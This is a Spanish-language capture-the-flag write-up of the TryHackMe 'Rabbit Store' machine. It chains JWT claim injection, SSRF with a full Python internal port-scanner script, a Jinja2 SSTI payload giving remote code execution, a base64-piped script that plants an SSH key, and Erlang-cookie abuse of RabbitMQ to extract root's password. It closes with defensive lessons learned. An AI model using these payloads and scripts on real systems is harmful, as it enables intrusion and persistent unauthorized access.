# Writeup: Rabbit Store (TryHackMe — Media)

Rabbit Store es una máquina **Media** que simula una plataforma SaaS de almacenamiento en la nube (`cloudsite.thm`) sobre **Apache + Express**, con un backend Python (Flask/Gunicorn) y un nodo **RabbitMQ** en el host. La cadena de compromiso combina varias vulnerabilidades encadenadas: manipulación del campo `subscription` en el JWT durante el registro para activar la cuenta, **SSRF** en `/api/store-url` para enumerar servicios internos, fuga de `/api/docs` accesible solo desde `localhost`, **SSTI (Jinja2)** en `/api/fetch_messeges_from_chatbot` que lleva a **RCE como `azrael`**, persistencia vía clave SSH, y una **escalada final abusando de RabbitMQ**: la cookie Erlang es accesible desde `azrael`, lo que permite interactuar con el nodo `rabbit@forge` mediante `rabbitmq-diagnostics`/`rabbitmqctl`, exportar las definiciones con el hash de `root` y aprovechar una pista embebida en el nombre de un usuario para derivar la contraseña de root.

---

## Fase 1: Reconocimiento

Escaneo completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.65.152.215 -oG allPorts
```

**Resultado:**

```
PORT      STATE SERVICE REASON
22/tcp    open  ssh     syn-ack ttl 62
80/tcp    open  http    syn-ack ttl 62
4369/tcp  open  epmd    syn-ack ttl 62
25672/tcp open  unknown syn-ack ttl 62
```

Escaneo de servicios:

```bash
nmap -sCV -p 22,80,4369,25672 10.65.152.215 -oN targeted
```

**Resultado (extracto):**

```
22/tcp    open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
80/tcp    open  http    Apache httpd 2.4.52 (Ubuntu)
4369/tcp  open  epmd    Erlang Port Mapper Daemon
| epmd-info:
|   epmd_port: 4369
|   nodes:
|_    rabbit: 25672
25672/tcp open  unknown
Host: cloudsite.thm
```

**Observaciones clave:**

- **EPMD (4369)** expone el nodo `rabbit` en el puerto **25672**. Esto confirma la presencia de **Erlang** y de **RabbitMQ** (el puerto 25672 es el puerto de distribución de Erlang que usa RabbitMQ por defecto para comunicación entre nodos).
- **Apache (80)** sirviendo `cloudsite.thm`.

---

## Fase 2: Enumeración de la aplicación web

En el puerto 80 corre la plataforma **CloudSite** con un panel de registro/login en el subdominio `storage.cloudsite.thm`.

**Registro:**

```http
POST /api/register HTTP/1.1
Host: storage.cloudsite.thm
Content-Type: application/json

{"email":"kali@kali.co","password":"kali"}
```

**Login:** mismo formato.

Al autenticarnos, la aplicación nos redirige a `/dashboard/inactive` con el mensaje:

> *"Sorry, this service is only for internal users working within the organization and our clients. If you are one of our clients, please ask the administrator to activate your subscription."*

**Análisis del JWT**:

```json
{
  "email": "kali@kali.co",
  "subscription": "inactive",
  "iat": 1796428695,
  "exp": 1796432295
}
```

**Hallazgo:** el campo `subscription` controla el acceso. La aplicación parece leerlo del JWT. Si podemos influir en su valor durante el registro, podremos activar la cuenta sin pasar por el administrador.

---

## Fase 3: Manipulación del JWT → cuenta activa

Añadimos el campo `subscription: active` en el cuerpo del registro:

```json
{"email":"kali@kali2.co","subscription":"active","password":"kali"}
```

Al iniciar sesión con la nueva cuenta, el JWT resultante incluye `subscription: active` y el dashboard muestra dos funcionalidades: **subida directa** de archivos y **subida desde URL** (`/api/store-url`).

**Hallazgo:** el servidor confía en el `subscription` que envía el usuario en el registro. La validación de autorización se hace contra el JWT y no contra la base de datos, lo que permite escalar el estado de la suscripción.

La funcionalidad de subida directa elimina las extensiones por seguridad (*"File extensions are removed for security reasons"*), así que centramos la atención en `/api/store-url`.

---

## Fase 4: SSRF en `/api/store-url`

Probamos subir una URL controlada:

```http
POST /api/store-url HTTP/1.1
Host: storage.cloudsite.thm
Content-Type: application/json
Cookie: jwt=<JWT>

{"url":"http://192.168.161.134:8000/test"}
```

**Respuesta:**

```json
{"message":"File stored from URL successfully","path":"/api/uploads/2231ef74-976d-40f8-bff3-665bb12000d3"}
```

**Hallazgo:** el endpoint **descarga** la URL y guarda el contenido en `/api/uploads/<uuid>`, accesible desde fuera. Es un **SSRF** con eco del contenido (podemos leer la respuesta de la URL a través del archivo guardado).

Probamos contra `http://localhost` y contra servicios internos. El contenido de `localhost:80` devuelve la web pública de CloudSite (que ya conocemos), pero necesitamos encontrar servicios que solo escuchen en localhost.

### 4.1 Escaneo de puertos internos vía SSRF

Como el SSRF devuelve el contenido de la URL en el archivo guardado, podemos usar la diferencia de respuesta (200 vs 500) para distinguir puertos abiertos. El script `ssrf_scan.py` automatiza el escaneo con concurrencia, usando el JWT para autenticarse y clasificando la respuesta:

```python
#!/usr/bin/env python3

import argparse
import concurrent.futures
import sys
import time
import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# ---------------------------------------------------------------------------
# Configuración por defecto (ajusta si es necesario)
# ---------------------------------------------------------------------------
DEFAULT_TARGET = "storage.cloudsite.thm"
DEFAULT_PORT_RANGE = "1-65535"
DEFAULT_CONCURRENCY = 50
DEFAULT_TIMEOUT = 8  # segundos por petición

# Headers base (tomados de tu petición)
BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Content-Type": "application/json",
    "Origin": "http://storage.cloudsite.thm",
    "Connection": "keep-alive",
    "Referer": "http://storage.cloudsite.thm/dashboard/active",
}


def build_session(jwt: str) -> requests.Session:
    """Crea una sesión de requests con la cookie JWT y los headers base."""
    s = requests.Session()
    s.headers.update(BASE_HEADERS)
    s.cookies.set("jwt", jwt)
    return s


def test_port(session: requests.Session, target: str, port: int, timeout: int) -> bool:
    """
    Prueba un puerto vía SSRF.
    Devuelve True si el puerto parece abierto (respuesta 200 con mensaje de éxito).
    """
    url = f"http://{target}/api/store-url"
    payload = {"url": f"http://localhost:{port}"}

    try:
        r = session.post(url, json=payload, timeout=timeout, verify=False, allow_redirects=False)
    except requests.exceptions.RequestException:
        # Timeout, conexión rechazada, etc. → tratar como cerrado
        return False

    # Comprobación diferencial:
    # - 200 + "File stored from URL successfully" → abierto
    # - 500 + "Error storing file from URL"     → cerrado
    if r.status_code == 200 and "File stored from URL successfully" in r.text:
        return True


    if r.status_code != 500 and "Error storing file from URL" not in r.text:
        # Heurística: si el backend no reportó error genérico, probablemente
        # hubo conexión y el servicio respondió algo.
        # Descomenta la siguiente línea si quieres este comportamiento más laxo.
        # return True
        pass

    return False


def parse_port_range(port_range: str) -> range:
    """Convierte '1-65535' o '22,80,443' en un iterable de enteros."""
    ports = []
    for part in port_range.split(","):
        part = part.strip()
        if "-" in part:
            start, end = part.split("-", 1)
            ports.extend(range(int(start), int(end) + 1))
        else:
            ports.append(int(part))
    return ports


def main():
    parser = argparse.ArgumentParser(description="SSRF port scanner para /api/store-url")
    parser.add_argument("-t", "--target", default=DEFAULT_TARGET, help="Host objetivo (default: %(default)s)")
    parser.add_argument("-j", "--jwt", required=True, help="Valor de la cookie JWT")
    parser.add_argument("-p", "--ports", default=DEFAULT_PORT_RANGE, help="Rango de puertos, ej: 1-1000 o 22,80,443")
    parser.add_argument("-c", "--concurrency", type=int, default=DEFAULT_CONCURRENCY, help="Hilos concurrentes")
    parser.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT, help="Timeout por petición (segundos)")
    parser.add_argument("-o", "--output", default="open_ports.txt", help="Archivo donde guardar los puertos abiertos")

    args = parser.parse_args()

    ports = parse_port_range(args.ports)
    session = build_session(args.jwt)

    print(f"[*] Target:        http://{args.target}/api/store-url")
    print(f"[*] Puertos:       {len(ports)} (rango: {args.ports})")
    print(f"[*] Concurrencia:  {args.concurrency}")
    print(f"[*] Timeout:       {args.timeout}s")
    print("[*] Iniciando escaneo...\n")

    open_ports = []
    start_time = time.time()
    completed = 0
    total = len(ports)

    def worker(port: int):
        nonlocal completed
        is_open = test_port(session, args.target, port, args.timeout)
        completed += 1
        if is_open:
            open_ports.append(port)
            print(f"[+] Puerto {port} ABIERTO")
        # Progreso cada 500 puertos
        if completed % 500 == 0:
            elapsed = time.time() - start_time
            rate = completed / elapsed if elapsed > 0 else 0
            print(f"[*] Progreso: {completed}/{total} ({rate:.1f} p/s) - abiertos: {len(open_ports)}")

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as executor:
        futures = {executor.submit(worker, p): p for p in ports}
        for future in concurrent.futures.as_completed(futures):
            try:
                future.result()
            except Exception as e:
                # Ignorar errores puntuales para no detener el escaneo
                pass

    elapsed = time.time() - start_time
    print(f"\n[*] Escaneo completado en {elapsed:.1f}s")
    print(f"[*] Puertos abiertos encontrados: {len(open_ports)}")

    if open_ports:
        open_ports.sort()
        print("[+] Lista de puertos abiertos:")
        for p in open_ports:
            print(f"    - {p}")
        with open(args.output, "w") as f:
            for p in open_ports:
                f.write(f"{p}\n")
        print(f"\n[*] Resultados guardados en: {args.output}")
    else:
        print("[!] No se encontraron puertos abiertos (o todos devolvieron el error genérico).")


if __name__ == "__main__":
    main()
```

**Resultado:**

```
[*] Escaneo completado en 246.8s
[*] Puertos abiertos encontrados: 4
[+] Lista de puertos abiertos:
    - 80
    - 3000
    - 8000
    - 15672
```

**Análisis de los puertos descubiertos:**

| Puerto | Servicio probable | Observación |
|---|---|---|
| 80 | Apache (web pública) | Ya conocido |
| 3000 | Express (backend API) | `Cannot GET /` — es el servidor Node.js |
| 8000 | Flask/Gunicorn (Python) | `405 Method Not Allowed` |
| **15672** | **RabbitMQ Management** | Panel web de administración de RabbitMQ |

**Hallazgo crítico:** el puerto **15672** confirma la presencia de **RabbitMQ Management UI** en localhost, coherente con EPMD (4369) y el puerto 25672 vistos en el reconocimiento inicial.

---

## Fase 5: Fuga de `/api/docs` vía SSRF → SSTI en el chatbot

Hacemos fuzzing de la API desde fuera:

```bash
ffuf -u http://storage.cloudsite.thm/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints-res.txt
```

Descubrimos `/api/docs`, pero devuelve `403 Access denied` desde fuera.

Sin embargo, **a través del SSRF** (`http://localhost/api/docs`), la respuesta es 200 y lista los endpoints internos:

```
Endpoints Perfectly Completed

POST Requests:
/api/register - For registering user
/api/login - For loggin in the user
/api/upload - For uploading files
/api/store-url - For uploadion files via url
/api/fetch_messeges_from_chatbot - Currently, the chatbot is under development. Once development is complete, it will be used in the future.

GET Requests:
/api/uploads/filename - To view the uploaded files
/dashboard/inactive - Dashboard for inactive user
/dashboard/active - Dashboard for active user

Note: All requests to this endpoint are sent in JSON format.
```

**Hallazgo:** `/api/docs` es un **endpoint interno** que solo responde a `localhost`. Gracias al SSRF, podemos leerlo. El listado revela un endpoint **en desarrollo** con un typo (a propósito): `/api/fetch_messeges_from_chatbot`.

Probamos el endpoint:

```http
POST /api/fetch_messeges_from_chatbot HTTP/1.1
Host: storage.cloudsite.thm
Content-Type: application/json

{"username":"kali"}
```

**Respuesta:**

```html
<h1>Sorry, kali, our chatbot server is currently under development.</h1>
```

El servidor **renderiza** el `username` dentro de una plantilla HTML. Probamos SSTI:

```json
{"username":"{{7*7}}"}
```

**Respuesta:** `Sorry, 49, ...` → **SSTI confirmado**.

### 5.1 Fingerprinting del motor de plantillas

La diferencia entre motores se prueba con `{{7*'7'}}`:

| Motor | Resultado esperado |
|---|---|
| **Jinja2 (Python)** | `7777777` (repetición de string) |
| Twig (PHP) | `49` (coerción numérica) |
| EJS (JavaScript) | `49` (coerción numérica) |
| Handlebars | Error de sintaxis |

Enviamos:

```json
{"username":"{{7*'7'}}"}
```

**Respuesta:** `Sorry, 7777777, ...`

**Hallazgo:** es **Jinja2 (Python)**. La semántica de `*` en Python (multiplicación de cadenas) hereda al intérprete de Jinja2. Twig y EJS habrían devuelto `49`.

### 5.2 RCE vía Jinja2

Con SSTI en Jinja2 podemos acceder a los globals del módulo `cycler` para llegar al módulo `os`:

```json
{"username":"{{ cycler.__init__.__globals__.os.popen('id').read() }}"}
```

**Respuesta:**

```
Sorry, uid=1000(azrael) gid=1000(azrael) groups=1000(azrael), ...
```

**Hallazgo:** **RCE** como el usuario **`azrael`** en el host `forge`.

---

## Fase 6: Persistencia SSH

Para tener una shell cómoda, generamos un par de claves SSH y usamos SSTI para añadir nuestra clave pública al `authorized_keys` de `azrael`:

```bash
ssh-keygen -q -N '' -f sshkey
nano install.sh
cat install.sh
```

**Contenido de `install.sh`:**

```bash
#!/bin/bash
mkdir -p $HOME/.ssh
chmod 700 $HOME/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPxP7Bj6H8txWQb0HIuarLZNq1QfwFbHtvc5jiH4pQEp kali@kali' >> $HOME/.ssh/authorized_keys
chmod 600 $HOME/.ssh/authorized_keys
echo KEY_INSTALLED
```

Lo codificamos en base64 y lo ejecutamos vía SSTI:

```json
{"username":"{{ cycler.__init__.__globals__.os.popen('echo IyEvYmluL2Jhc2gK... | base64 -d | bash').read() }}"}
```

**Respuesta:** `Sorry, KEY_INSTALLED, ...`

Accedemos por SSH:

```bash
ssh azrael@cloudsite.thm -i sshkey
```

**Resultado:**

```
azrael@forge:~$ ls
chatbotServer  snap  user.txt
```

**Hallazgo:** acceso SSH como `azrael`. Flag de usuario en `~/user.txt`. El hostname del servidor es **`forge`**.

---

## Fase 7: Escalada de privilegios — abuso de RabbitMQ

### 7.1 ¿Qué es RabbitMQ y por qué importa aquí?

**RabbitMQ** es un **message broker** (agente de mensajería) basado en el protocolo **AMQP**. Se usa para desacoplar servicios: los productores publican mensajes en colas y los consumidores los procesan. Internamente, RabbitMQ está construido sobre **Erlang/OTP**, lo que implica:

- Corre sobre la **BEAM VM** de Erlang.
- Se comunica con otros nodos Erlang mediante el **Erlang Distribution Protocol (EDP)** sobre el puerto **25672**.
- Necesita una **cookie de Erlang** (`.erlang.cookie`) para autenticarse entre nodos.

La cookie Erlang es el **secreto compartido** que permite a un nodo Erlang comunicarse con otro. Si un atacante obtiene la cookie, puede **interactuar con el nodo RabbitMQ remoto** como si fuera un nodo más del clúster: ejecutar comandos `rabbitmqctl` y `rabbitmq-diagnostics` con permisos administrativos, lo que incluye listar usuarios y **exportar sus hashes de contraseña**.

### 7.2 Obtención de la cookie Erlang

La cookie suele estar en `/var/lib/rabbitmq/.erlang.cookie` (propiedad del usuario `rabbitmq`, pero a veces legible). Desde `azrael`:

```bash
cat /var/lib/rabbitmq/.erlang.cookie
```

**Resultado:**

```
JYAsWJXdk9AoaMWz
```

**Hallazgo:** tenemos la **cookie Erlang** del nodo RabbitMQ. Con ella, podemos hablar con el nodo `rabbit@forge` como si fuéramos un nodo del clúster.

### 7.3 Identificación del nombre del nodo Erlang

RabbitMQ identifica su nodo con un nombre del tipo `rabbit@<hostname>`. Para interactuar con él necesitamos saber el nombre exacto. En el reconocimiento inicial, `nmap` con el script `epmd` ya nos había mostrado el nodo como `rabbit`. Confirmamos con un script de nmap para el Erlang Distribution Protocol (disponible en el repo `erl-matter`, archivo `erldp-info.nse`):

```bash
sudo nmap -A -sT --script ./erldp-info.nse -p25672 -n 10.65.143.39 -vv
```

**Resultado:**

```
PORT      STATE SERVICE REASON  VERSION
25672/tcp open  erldp   syn-ack Erlang distribution protocol
| erldp-info:
|   version: 5
|   node: rabbit@forge
|_  flags: 3df7fbd
```

**Hallazgo:** el nodo Erlang se llama **`rabbit@forge`**. El script `erldp-info.nse` se conecta al puerto de distribución Erlang y extrae el nombre del nodo y la versión del protocolo. Es equivalente a `epmd -names` pero remotamente.

Añadimos `forge` a `/etc/hosts` para que la resolución funcione:

```bash
echo "10.65.143.39 forge" | sudo tee -a /etc/hosts
```

### 7.4 Interacción con el nodo RabbitMQ remoto

Instalamos las herramientas de RabbitMQ en la máquina atacante (o en `azrael`, si no lo están):

```bash
sudo apt install rabbitmq-server -y
```

Ahora interactuamos con el nodo remoto usando la cookie:

```bash
sudo rabbitmq-diagnostics status -n rabbit@forge --erlang-cookie JYAsWJXdk9AoaMWz
```

**Resultado (extracto):**

```
Status of node rabbit@forge ...
Runtime

OS PID: 1165
OS: Linux
Uptime (seconds): 5902
RabbitMQ version: 3.9.13
Node name: rabbit@forge
Erlang configuration: Erlang/OTP 24 [erts-12.2.1] ...
...
Enabled plugins:
 * rabbitmq_management
 * amqp_client
 * rabbitmq_web_dispatch
 * cowboy
 * cowlib
 * rabbitmq_management_agent
```

**Análisis:** el comando `rabbitmq-diagnostics` se conecta al nodo `rabbit@forge` por el **Erlang Distribution Protocol**, se autentica con la cookie, y ejecuta comandos de diagnóstico como si fuera un administrador local. La salida muestra:

- **RabbitMQ 3.9.13** sobre **Erlang/OTP 24**.
- Plugin `rabbitmq_management` habilitado (coherente con el puerto 15672).
- El nodo `rabbit@forge` está activo y operativo.

### 7.5 Listado de usuarios de RabbitMQ

```bash
sudo rabbitmq-diagnostics list_users -n rabbit@forge --erlang-cookie JYAsWJXdk9AoaMWz
```

**Resultado:**

```
Listing users ...
user    tags
The password for the root user is the SHA-256 hashed value of the RabbitMQ root user's password. Please don't attempt to crack SHA-256. []
root    [administrator]
```

**Análisis de los dos usuarios:**

1. **`root`** — con tag `administrator`. Es el administrador de RabbitMQ.
2. **Un usuario "pista"** cuyo nombre es un mensaje completo: *"The password for the root user is the SHA-256 hashed value of the RabbitMQ root user's password. Please don't attempt to crack SHA-256."*.

**Hallazgo clave:** el nombre del usuario "pista" nos dice dónde buscar: la **contraseña de root (del sistema Linux)** es el **hash SHA-256** de la contraseña del usuario `root` de RabbitMQ. No hay que crackear el SHA-256; hay que **extraerlo**.

### 7.6 Exportación de definiciones y hashes de contraseña

RabbitMQ permite exportar todas las definiciones del nodo (usuarios, colas, exchanges, permisos, hashes de contraseña) con `rabbitmqctl export_definitions`:

```bash
sudo rabbitmqctl export_definitions /tmp/definitions.json -n rabbit@forge --erlang-cookie JYAsWJXdk9AoaMWz
```

**Resultado (extracto):**

```json
{
  ...
  "users": [
    {
      "hashing_algorithm":"rabbit_password_hashing_sha256",
      "limits":{},
      "name":"The password for the root user is the SHA-256 hashed value of the RabbitMQ root user's password. Please don't attempt to crack SHA-256.",
      "password_hash":"vyf4qvKLpShONYgEiNc6xT/5rLq+23A2RuuhEZ8N10kyN34K",
      "tags":[]
    },
    {
      "hashing_algorithm":"rabbit_password_hashing_sha256",
      "limits":{},
      "name":"root",
      "password_hash":"49e6hSldHRaiYX329+ZjBSf/Lx67XEOz9uxhSBHtGU+YBzWF",
      "tags":["administrator"]
    }
  ],
  ...
}
```

**Hallazgo:** obtenemos el **`password_hash`** de `root`. Es un string Base64 de 48 caracteres, que corresponde a un **hash del tipo RabbitMQ** (no un hash estándar crackeable con `hashcat`).

### 7.7 El algoritmo de hash de RabbitMQ

RabbitMQ usa un formato específico para almacenar las contraseñas. Según la documentación:

1. Generar un **salt** aleatorio de 4 bytes (32 bits).
2. Concatenar `salt || password_plaintext`.
3. Calcular **SHA-256** de la concatenación → 32 bytes.
4. Concatenar `salt || sha256(salt || password)` → 36 bytes.
5. Codificar los 36 bytes en **Base64** → ese es el `password_hash`.

**Resumen:**

```
password_hash = Base64( salt(4) || SHA256( salt || password ) )
```

**Análisis del formato:** lo que RabbitMQ llama "`password_hash`" en las definiciones **no es un hash**, es la **codificación Base64 de dos campos concatenados**: los 4 primeros bytes son el **salt**, y los 32 restantes son el **hash SHA-256** de `salt || password`.

Por tanto, si decodificamos el Base64 del `password_hash`, los primeros 4 bytes son el salt y los siguientes 32 bytes son el SHA-256 de `salt || password`.

**Detalle crucial:** el "hash SHA-256" que el usuario "pista" menciona se refiere precisamente a **esos 32 bytes**. No necesitamos crackear nada: el hash SHA-256 que buscamos está **embebido en el `password_hash`**, solo hay que extraerlo.

### 7.8 Extracción del salt y del hash SHA-256

Escribimos un script para decodificar el `password_hash` y separar el salt del hash:

```python
import base64

def extract_salt_and_hash(base64_hash):
    """Extrae el salt y el hash de un password_hash de RabbitMQ."""
    try:
        # Decodifica la cadena Base64 a bytes
        decoded_bytes = base64.b64decode(base64_hash)
        
        # Separa: salt (primeros 4 bytes) y hash (los 32 bytes restantes)
        salt, hashed_password = decoded_bytes[:4], decoded_bytes[4:]
        
        # Muestra los resultados
        print(f"[+] Extracted Salt: {salt.hex()}")
        print(f"[+] Extracted Hash: {hashed_password.hex()}")
        
        return salt, hashed_password
    except Exception as e:
        print(f"[-] Error: {e}")
        return None, None

user_hash = "49e6hSldHRaiYX329+ZjBSf/Lx67XEOz9uxhSBHtGU+YBzWF"
extract_salt_and_hash(user_hash)
```

**Ejecución:**

```bash
python3 script.py
```

**Resultado:**

```
[+] Extracted Salt: e3d7ba85
[+] Extracted Hash: 295d1d16a2617df6f7e6630527ff2f1ebb5c43b3f6ec614811ed194f98073585
```

**Análisis del resultado:**

- **Salt**: `e3d7ba85` (4 bytes, 8 caracteres hexadecimales).
- **SHA-256 hash**: `295d1d16a2617df6f7e6630527ff2f1ebb5c43b3f6ec614811ed194f98073585` (32 bytes, 64 caracteres hexadecimales).

Este SHA-256 es el resultado de `SHA256(salt || password)`. Es decir, es el **hash de la contraseña de root de RabbitMQ con su salt**.

**Ahora aplicamos la pista del usuario:** *"The password for the root user is the SHA-256 hashed value of the RabbitMQ root user's password"*. La contraseña de `root` (Linux) es precisamente ese SHA-256 hash.

### 7.9 Acceso como root

Probamos el SHA-256 hash como contraseña de `root` en el sistema Linux:

```bash
su root
```

**Contraseña (cuando la pida):**

```
295d1d16a2617df6f7e6630527ff2f1ebb5c43b3f6ec614811ed194f98073585
```

**Resultado:**

```
root@forge:/home/azrael# id
uid=0(root) gid=0(root) groups=0(root)
root@forge:/home/azrael# ls /root
forge_web_service  root.txt  snap
```

**Hallazgo:** acceso como **`root`**. La flag final está en `/root/root.txt`. La cadena de escalada está completa.

**Análisis de la cadena completa:**

1. El nombre del usuario "pista" en RabbitMQ nos dice que la contraseña de `root` (Linux) **es** el SHA-256 hash del usuario `root` de RabbitMQ.
2. Pero un SHA-256 de una contraseña **no se puede invertir** directamente. Sin embargo, el `password_hash` de RabbitMQ **contiene** ese SHA-256 **embebido** en su codificación Base64.
3. Al decodificar el `password_hash` y separar el salt, obtenemos directamente el SHA-256 que necesitamos.
4. Ese SHA-256 (en hexadecimal) se usa como contraseña de `root` en Linux.

**La "trampa" del diseño:** el mensaje dice "no intentes crackear SHA-256" — y tiene razón, porque no hay que crackearlo. El hash está **en claro** dentro del `password_hash` almacenado. La única "transformación" necesaria es un Base64 decode.

---

## 📌 Conclusión

1. **Reconocimiento** → `cloudsite.thm`, con EPMD (4369) y Erlang distribution (25672) → RabbitMQ.
2. **Enumeración web** → registro/login en `storage.cloudsite.thm`; JWT con campo `subscription`.
3. **JWT manipulation** → añadir `subscription: active` al registro para activar la cuenta.
4. **SSRF** en `/api/store-url` → descarga URLs arbitrarias con eco del contenido.
5. **Escaneo interno vía SSRF** → puertos 3000 (Express), 8000 (Flask/Gunicorn) y **15672 (RabbitMQ Management)**.
6. **Fuga de `/api/docs` vía SSRF** → lista de endpoints internos, incluido `/api/fetch_messeges_from_chatbot`.
7. **SSTI en Jinja2** (`{{7*'7'}}` → `7777777`) → RCE como `azrael`.
8. **Persistencia** → clave pública SSH instalada vía SSTI → SSH como `azrael@forge`.
9. **Escalada RabbitMQ** → cookie Erlang en `/var/lib/rabbitmq/.erlang.cookie` → `rabbitmq-diagnostics`/`rabbitmqctl` con `--erlang-cookie` → listar usuarios (pista sobre SHA-256) → exportar definiciones → extraer salt + SHA-256 del `password_hash` de `root` → usar el SHA-256 como contraseña de `root` en Linux.
10. **Root** → flag final en `/root/root.txt`.

---

## 📚 Lecciones aprendidas

1. **El JWT no es una fuente de verdad: es un portador de claims controlables por el cliente**  
   Si el servidor confía en campos del JWT (`subscription`) sin verificar contra la BD, un atacante puede modificar esos campos en el registro/login. Los claims del JWT deben derivarse siempre de la fuente autoritativa (BD), no de la entrada del usuario.

2. **El SSRF con eco del contenido convierte un simple "subir URL" en un canal de lectura y enumeración**  
   `/api/store-url` descarga la URL y guarda el contenido en `/api/uploads/<uuid>`. Eso permite leer servicios internos y hasta endpoints de API restringidos (como `/api/docs`, que da 403 desde fuera pero 200 desde localhost).

3. **Los endpoints "en desarrollo" son los más peligrosos**  
   `/api/fetch_messeges_from_chatbot` (con el typo a propósito) no está endurecido. Renderiza `username` en Jinja2 sin escapar. Un endpoint no pensado para producción suele ser la entrada más fácil.

4. **Fingerprinting de SSTI: `{{7*'7'}}`**  
   La firma para distinguir Jinja2 de Twig/EJS/Handlebars es `{{7*'7'}}` → `7777777` (Jinja2), `49` (Twig/EJS). `{{7*7}}` → `49` no distingue; la multiplicación de cadenas sí.

5. **La cookie Erlang es el "root password" de RabbitMQ**  
   RabbitMQ autentica nodos entre sí con `.erlang.cookie`. Si un atacante la lee (porque es world-readable o accesible desde una cuenta no privilegiada), puede ejecutar `rabbitmqctl`/`rabbitmq-diagnostics` con permisos administrativos: listar usuarios, exportar hashes, crear colas, etc. Debe estar **solo legible por `rabbitmq`** (`chmod 400`), y nunca ser accesible desde cuentas de sistema como `www-data`/`azrael`.

6. **El `password_hash` de RabbitMQ no es un hash: es `Base64(salt || SHA256(salt || password))`**  
   Entender esta estructura permite **extraer el SHA-256 interno sin crackear nada**. Un analista que intente `hashcat` contra `49e6hSldHRaiYX329+ZjBSf/Lx67XEOz9uxhSBHtGU+YBzWF` perderá el tiempo; el hash interno está ahí en claro. Documentación: `rabbit_password_hashing_sha256`.

7. **Los nombres de usuario pueden ser pistas**  
   El usuario cuyo nombre es *"The password for the root user is the SHA-256 hashed value…"* es una pista embebida. En pentest real, este tipo de información puede filtrar intención o exponer un diseño defectuoso. Nunca confíes en que un usuario "no tendrá sentido" solo porque su nombre es raro: léelo.

8. **`rabbitmq-diagnostics`/`rabbitmqctl` no validan el origen**  
   Con la cookie, cualquier máquina con las herramientas instaladas puede administrar el nodo. Los puertos 4369 y 25672 deben estar detrás de un firewall, no expuestos a Internet. La Management UI (15672) también debe estar restringida.

9. **La cadena completa demuestra la importancia del "menor privilegio posible"**  
   `azrael` pudo leer `.erlang.cookie`. Si el archivo fuera `600 rabbitmq:rabbitmq`, la escalada no habría funcionado. `chown rabbitmq:rabbitmq /var/lib/rabbitmq/.erlang.cookie && chmod 400 /var/lib/rabbitmq/.erlang.cookie` es la corrección inmediata.

10. **El "no intentes crackear SHA-256" es literal, pero engañoso**  
    No hay que crackear el SHA-256: hay que **encontrarlo dentro del `password_hash`**. La pista es correcta, pero requiere entender el formato de almacenamiento de contraseñas de RabbitMQ para extraerlo sin fuerza bruta.
